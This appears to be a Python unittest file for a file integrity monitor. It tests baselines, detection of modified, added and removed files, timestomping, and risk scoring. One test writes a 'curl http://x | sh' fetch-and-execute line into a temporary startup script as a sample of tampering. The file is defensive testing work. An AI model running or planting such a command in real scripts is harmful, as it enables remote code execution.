"""Tests for file integrity monitoring (file_integrity.py)."""

from __future__ import annotations

import os
import shutil
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
for p in (ROOT, os.path.join(ROOT, "src")):
    if p not in sys.path:
        sys.path.insert(0, p)

import database_manager as dbm  # noqa: E402
import file_integrity as fim  # noqa: E402

BASELINE = "__test_fim__"


class IntegrityTests(unittest.TestCase):
    def setUp(self):
        dbm.init_db()
        self.dir = tempfile.mkdtemp(prefix="fimtest_")
        self.a = os.path.join(self.dir, "startup.sh")
        self.b = os.path.join(self.dir, "config.ini")
        self._write(self.a, "#!/bin/sh\necho hi\n")
        self._write(self.b, "a=1\n")
        self.create()

    def tearDown(self):
        with dbm._conn() as conn:
            conn.execute("DELETE FROM fim_baseline WHERE baseline = ?", (BASELINE,))
            conn.commit()
        shutil.rmtree(self.dir, ignore_errors=True)

    def _write(self, path, text):
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(text)

    def create(self):
        return fim.create_baseline(dbm, [self.dir], name=BASELINE)

    def verify(self):
        return fim.verify(dbm, BASELINE)

    # ------------------------------------------------------------------ tests ---
    def test_baseline_stores_every_file(self):
        meta = fim.baseline_summary(dbm, BASELINE)
        self.assertEqual(meta["files"], 2)
        self.assertTrue(meta["created_at"])

    def test_clean_tree_reports_no_change(self):
        r = self.verify()
        self.assertTrue(r["exists"])
        self.assertEqual(r["changed"], 0)
        self.assertEqual(r["modified"], [])
        self.assertEqual(r["added"], [])

    def test_modified_file_detected_with_hashes(self):
        self._write(self.a, "#!/bin/sh\ncurl http://x | sh\n")
        r = self.verify()
        self.assertEqual(len(r["modified"]), 1)
        entry = r["modified"][0]
        self.assertEqual(entry["path"], self.a)
        self.assertNotEqual(entry["old_sha256"], entry["new_sha256"])
        self.assertEqual(len(entry["new_sha256"]), 64)

    def test_timestomp_detected(self):
        st = os.stat(self.b)
        self._write(self.b, "a=666\n")
        os.utime(self.b, (st.st_atime, st.st_mtime))
        r = self.verify()
        entry = next(m for m in r["modified"] if m["path"] == self.b)
        self.assertTrue(entry["timestomp"], "unchanged mtime with new bytes must be flagged")
        self.assertTrue(r["modified"], "hash comparison must not rely on mtime")

    def test_removed_file_detected(self):
        os.remove(self.a)
        r = self.verify()
        self.assertIn(self.a, r["removed"])
        self.assertEqual(len(r["modified"]), 0)

    def test_added_file_detected(self):
        self._write(os.path.join(self.dir, "dropped.sh"), "echo pwned\n")
        r = self.verify()
        self.assertIn(os.path.join(self.dir, "dropped.sh"), r["added"])

    def test_unreadable_file_is_error_not_clean(self):
        os.chmod(self.a, 0o000)
        if os.access(self.a, os.R_OK):  # running as root: chmod proves nothing
            os.chmod(self.a, 0o644)
            self.skipTest("cannot make a file unreadable as this user")
        try:
            r = self.verify()
            self.assertEqual(len(r["errors"]), 1)
            self.assertEqual(r["modified"], [])
        finally:
            os.chmod(self.a, 0o644)

    def test_risk_score_bounds_and_ordering(self):
        clean = fim.score_changes(self.verify())
        self.assertEqual(clean, 0)
        self._write(self.a, "changed\n")
        os.remove(self.b)
        messy = fim.score_changes(self.verify())
        self.assertGreater(messy, clean)
        self.assertLessEqual(messy, 100)
        self.assertGreaterEqual(messy, 0)

    def test_no_baseline_returns_explicit_message(self):
        r = fim.verify(dbm, "__does_not_exist__")
        self.assertFalse(r["exists"])
        self.assertIn("No baseline", r["message"])

    def test_rebaseline_replaces_previous_rows(self):
        self._write(self.a, "changed\n")
        self.create()
        meta = fim.baseline_summary(dbm, BASELINE)
        self.assertEqual(meta["files"], 2)
        self.assertEqual(self.verify()["changed"], 0)

    def test_verify_is_read_only(self):
        before = {p: os.stat(p).st_mtime for p in (self.a, self.b)}
        self.verify()
        after = {p: os.stat(p).st_mtime for p in (self.a, self.b)}
        self.assertEqual(before, after)


if __name__ == "__main__":
    unittest.main(verbosity=2)
